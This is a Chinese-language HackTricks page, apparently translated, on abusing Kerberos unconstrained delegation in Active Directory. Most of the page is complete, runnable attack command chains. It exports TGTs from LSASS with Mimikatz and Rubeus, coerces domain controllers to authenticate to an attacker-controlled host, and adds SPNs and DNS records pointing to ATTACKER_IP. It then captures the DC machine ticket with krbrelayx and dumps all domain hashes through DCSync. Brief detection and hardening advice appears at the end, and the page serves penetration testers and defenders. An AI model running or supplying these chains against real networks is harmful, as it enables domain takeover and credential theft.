# <span class="translation-source-anchor" id="unconstrained-delegation"></span>不受约束的委派

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>不受约束的委派

这是域管理员可以为域内任意**计算机**设置的一项功能。之后，每当**用户登录**这台计算机时，该用户的**TGT 副本**就会随 DC 提供的 TGS 一起**发送**，并**保存在 LSASS 的内存中**。因此，如果你在这台计算机上拥有管理员权限，就可以**导出票据并冒充用户**访问任意计算机。

因此，如果域管理员登录到启用了“不受约束委派”功能的计算机，而你在该计算机上拥有本地管理员权限，就可以导出票据并在任意位置冒充域管理员（域权限提升）。

你可以检查 [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) 属性是否包含 [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>)，以**查找带有此属性的计算机对象**。你可以使用 LDAP 筛选器 ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’ 来实现，powerview 也使用了这个筛选器：

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

使用 **Mimikatz** 或 **Rubeus** 将管理员（或受害用户）的票证加载到内存中，以执行 [**传递票证**](pass-the-ticket.md)。\
更多信息：[https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**在 ired.team 查看有关不受约束委派的更多信息。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**强制身份验证**

如果攻击者能够**攻陷一台允许“不受约束委派”的计算机**， 就可以**诱使**一台**打印服务器**向其**自动登录**，从而将 TGT**保存在服务器内存中**。\
然后，攻击者可以执行**票据传递攻击来冒充**打印服务器计算机账户对应的用户。

要让打印服务器向任意计算机发起登录，可以使用[**SpoolSample**](https://github.com/leechristensen/SpoolSample)：

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

如果 TGT 来自域控制器，你可以执行[**DCSync 攻击**](acl-persistence-abuse/index.html#dcsync)，获取 DC 上的所有哈希值。\
[**在 ired.team 查看有关此攻击的更多信息。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

在此查找其他**强制身份验证**的方法：


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

任何能够诱使受害者通过 **Kerberos** 向你的不受约束委派主机进行身份验证的手段都可行。在现代环境中，这通常意味着根据 RPC 接口是否可访问，用 **PetitPotam**、**DFSCoerce**、**ShadowCoerce**、**MS-EVEN** 或基于 **WebClient/WebDAV** 的诱导方式，替代经典的 PrinterBug 流程。

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>滥用配置了不受约束委派的用户/服务账户

不受约束委派**并不局限于计算机对象**。**用户/服务账户**也可以配置为 `TRUSTED_FOR_DELEGATION`。在这种情况下，实际要求是该账户必须能够接收发往其**所拥有的 SPN** 的 Kerberos 服务票据。

这会带来两种非常常见的攻击路径：

1. 你攻破启用了非约束委派的**用户账户**的密码/哈希，然后向同一账户**添加 SPN**。
2. 该账户已经有一个或多个 SPN，但其中一个指向**已失效/已停用的主机名**；只需重新创建缺失的**DNS A 记录**，无需修改 SPN 集合即可劫持身份验证流程。<sup>[[8]](#references)</sup>

最简 Linux 流程：

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- 当启用了非约束委派的主体是**服务账户**，而你只有它的凭据、无法在已加入域的主机上执行代码时，这种方式尤其有用。
- 如果目标用户已有**失效的 SPN**，重新创建对应的**DNS 记录**可能比在 AD 中写入新的 SPN 更不易引起注意。
- 近期以 Linux 为核心的攻击手法会使用 `addspn.py`、`dnstool.py`、`krbrelayx.py` 和一种强制身份验证手段；完成整个攻击链不需要接触 Windows 主机。

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>利用攻击者创建的计算机滥用非约束委派

现代域通常设有 `MachineAccountQuota > 0`（默认值为 10），允许任何已通过身份验证的主体创建最多 N 个计算机对象。如果你还拥有 `SeEnableDelegationPrivilege` 令牌特权（或等效权限），就可以将新创建的计算机设置为受信任的非约束委派对象，并从特权系统收集传入的 TGT。<sup>[[1]](#references)</sup>

总体流程：

1) 创建一台由你控制的计算机

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) 让虚假主机名可在域内解析

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) 在攻击者控制的计算机上启用非约束委派

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

原理：启用非约束委派后，启用了委派功能的计算机上的 LSA 会缓存传入的 TGT。如果你诱使 DC 或特权服务器向你的虚假主机进行身份验证，其机器 TGT 就会被存储起来，并可导出。

4) 以导出模式启动 krbrelayx 并准备 Kerberos 材料

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) 诱使 DC/服务器向你的虚假主机进行身份验证

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

机器进行身份验证时，krbrelayx 会保存 ccache 文件，例如：

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) 使用捕获到的 DC 机器 TGT 执行 DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

说明和要求：

- `MachineAccountQuota > 0`允许非特权用户创建计算机；否则需要明确授予相应权限。
- 在计算机上设置 `TRUSTED_FOR_DELEGATION` 需要 `SeEnableDelegationPrivilege`（或域管理员权限）。
- 确保名称解析指向你的虚假主机（DNS A 记录），以便 DC 能通过 FQDN 访问它。
- 强制身份验证需要可用的攻击向量（PrinterBug/MS-RPRN、EFSRPC/PetitPotam、DFSCoerce、MS-EVEN 等）。如果可能，请在 DC 上禁用这些功能。
- 如果受害者帐户被标记为 **“帐户敏感，不能委派”**，或属于 **Protected Users**，转发的 TGT 将不会包含在服务票证中，因此这条链无法获得可重复使用的 TGT。<sup>[[9]](#references)</sup>
- 如果在进行身份验证的客户端/服务器上启用了 **Credential Guard**，Windows 会阻止 **Kerberos 无约束委派**，这可能导致从操作者的角度来看，原本有效的强制触发路径失效。

检测与加固建议：

- 当 UAC 设置了 `TRUSTED_FOR_DELEGATION` 时，对事件 ID 4741（创建计算机帐户）以及 4742/4738（更改计算机/用户帐户）发出警报。
- 监控域区域中是否出现异常的 DNS A 记录新增。
- 留意来自异常主机的 4768/4769 事件，以及 DC 对非 DC 主机进行身份验证的情况是否激增。
- 将 `SeEnableDelegationPrivilege` 限制为最小必要范围，在可行时将 `MachineAccountQuota=0`，并在 DC 上禁用 Print Spooler。强制启用 LDAP 签名和通道绑定。

### <span class="translation-source-anchor" id="mitigation"></span>缓解措施

- 将 DA/Admin 登录限制在特定服务中
- 为特权帐户设置“帐户敏感，不能委派”。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [HTB：Delegate — SYSVOL 凭据 → 定向 Kerberoast → 无约束委派 → DCSync 获取 DA 权限](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – 通过不受限制的委派攻陷域](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec（CME 分支）](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Active Directory 中的无约束委派](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Protected Users 安全组](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – 通过 DC 打印服务器和 Kerberos 委派攻陷域](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
